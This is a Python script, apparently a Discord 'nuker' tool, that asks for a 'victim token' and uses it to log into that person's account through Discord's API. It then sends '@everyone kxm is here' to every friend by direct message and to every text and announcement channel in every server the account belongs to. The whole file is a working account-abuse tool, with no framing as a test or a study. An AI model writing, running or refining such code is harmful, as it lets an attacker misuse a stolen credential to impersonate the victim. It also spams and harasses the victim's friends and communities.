import os
import time
import requests
from pystyle import Colorate, Colors

COLOR = Colors.orange
MESSAGE_TEXT = "@everyone kxm is here"

ascii_banner = r"""
__                                          
                      / /___  ______ ___                           
                     / //_/ |/_/ __ `__ \                          
                    / ,< _>  </ / / / / /                          
       ___         /_/|_/_/|_/_/ /_/_/_/             __            
  ____/ (_)_____________  _________/ /  ____  __  __/ /_____  _____
 / __  / / ___/ ___/ __ \/ ___/ __  /  / __ \/ / / / //_/ _ \/ ___/
/ /_/ / (__  ) /__/ /_/ / /  / /_/ /  / / / / /_/ / ,< /  __/ /    
\__,_/_/____/\___/\____/_/   \__,_/  /_/ /_/\__,_/_/|_|\___/_/     
"""

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_box(title, lines):
    width = 56
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))
    print(Colorate.Color(COLOR, f"| {title.center(width-2)} |"))
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))
    for line in lines:
        if len(line) > width - 2: line = line[:width - 5] + "..."
        print(Colorate.Color(COLOR, f"| {line:<{width-2}} |"))
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))

def run():
    clear()
    print(Colorate.Color(COLOR, ascii_banner))
    print(Colorate.Color(COLOR, "+-----------------------------------------------------------+\n"))

    token = input(Colorate.Color(COLOR, " victim token: ")).strip()
    if not token:
        return

    headers = {
        "Authorization": token, 
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    }

    print(Colorate.Color(COLOR, "\n [*] checking token..."))
    r = requests.get("https://discord.com/api/v10/users/@me", headers=headers)

    if r.status_code != 200:
        print(Colorate.Color(COLOR, f" [!] invalid token (code: {r.status_code})"))
        return

    user = r.json()
    print(Colorate.Color(COLOR, f" [+] logged in as: {user['username']} (ID: {user['id']})"))

    print(Colorate.Color(COLOR, "\n [*] fetching friends..."))
    friends_req = requests.get("https://discord.com/api/v10/users/@me/relationships", headers=headers)

    if friends_req.status_code != 200:
        print(Colorate.Color(COLOR, f" [!] API ERROR: {friends_req.text}"))
    else:
        friends = friends_req.json()
        if isinstance(friends, list):
            valid_friends = [f for f in friends if f.get('type') == 1]
            print(Colorate.Color(COLOR, f" [+] found {len(valid_friends)} REAL friends."))

            for f in valid_friends:
                friend_id = f['user']['id']
                friend_name = f['user']['username']

                dm_res = requests.post("https://discord.com/api/v10/users/@me/channels", headers=headers, json={"recipient_id": friend_id})

                if dm_res.status_code == 200:
                    dm_channel_id = dm_res.json()['id']
                    msg_res = requests.post(f"https://discord.com/api/v10/channels/{dm_channel_id}/messages", headers=headers, json={"content": MESSAGE_TEXT})

                    if msg_res.status_code == 200:
                        print(Colorate.Color(COLOR, f" [+] DM sent to: {friend_name}"))
                    else:
                        print(Colorate.Color(COLOR, f" [!] DM error to {friend_name} (code: {msg_res.status_code})"))
                else:
                    print(Colorate.Color(COLOR, f" [!] cannot open chat with {friend_name} (code: {dm_res.status_code})"))

    print(Colorate.Color(COLOR, "\n [*] fetching servers..."))
    guilds_req = requests.get("https://discord.com/api/v10/users/@me/guilds", headers=headers)
    guilds = guilds_req.json() if guilds_req.status_code == 200 else []

    server_sent = 0
    if isinstance(guilds, list) and guilds:
        print(Colorate.Color(COLOR, f" [+] discord returned {len(guilds)} servers."))

        for g in guilds:
            guild_id = g.get('id')
            ch_res = requests.get(f"https://discord.com/api/v10/guilds/{guild_id}/channels", headers=headers)

            if ch_res.status_code != 200: continue

            for c in ch_res.json():
                if c.get('type') in [0, 5]:
                    ch_id = c.get('id')
                    res = requests.post(f"https://discord.com/api/v10/channels/{ch_id}/messages", headers=headers, json={"content": MESSAGE_TEXT})

                    if res.status_code == 200:
                        server_sent += 1
                        print(Colorate.Color(COLOR, f" [+] sent on: {g.get('name')} / #{c.get('name')}"), end="\r")
                        time.sleep(1.5)
    else:
        print(Colorate.Color(COLOR, " [-] no servers (0)."))

    print("\n")
    print_box("SUMMARY", [
        f"Servers: sent {server_sent} messages.",
        f"Friends: check logs above.",
    ])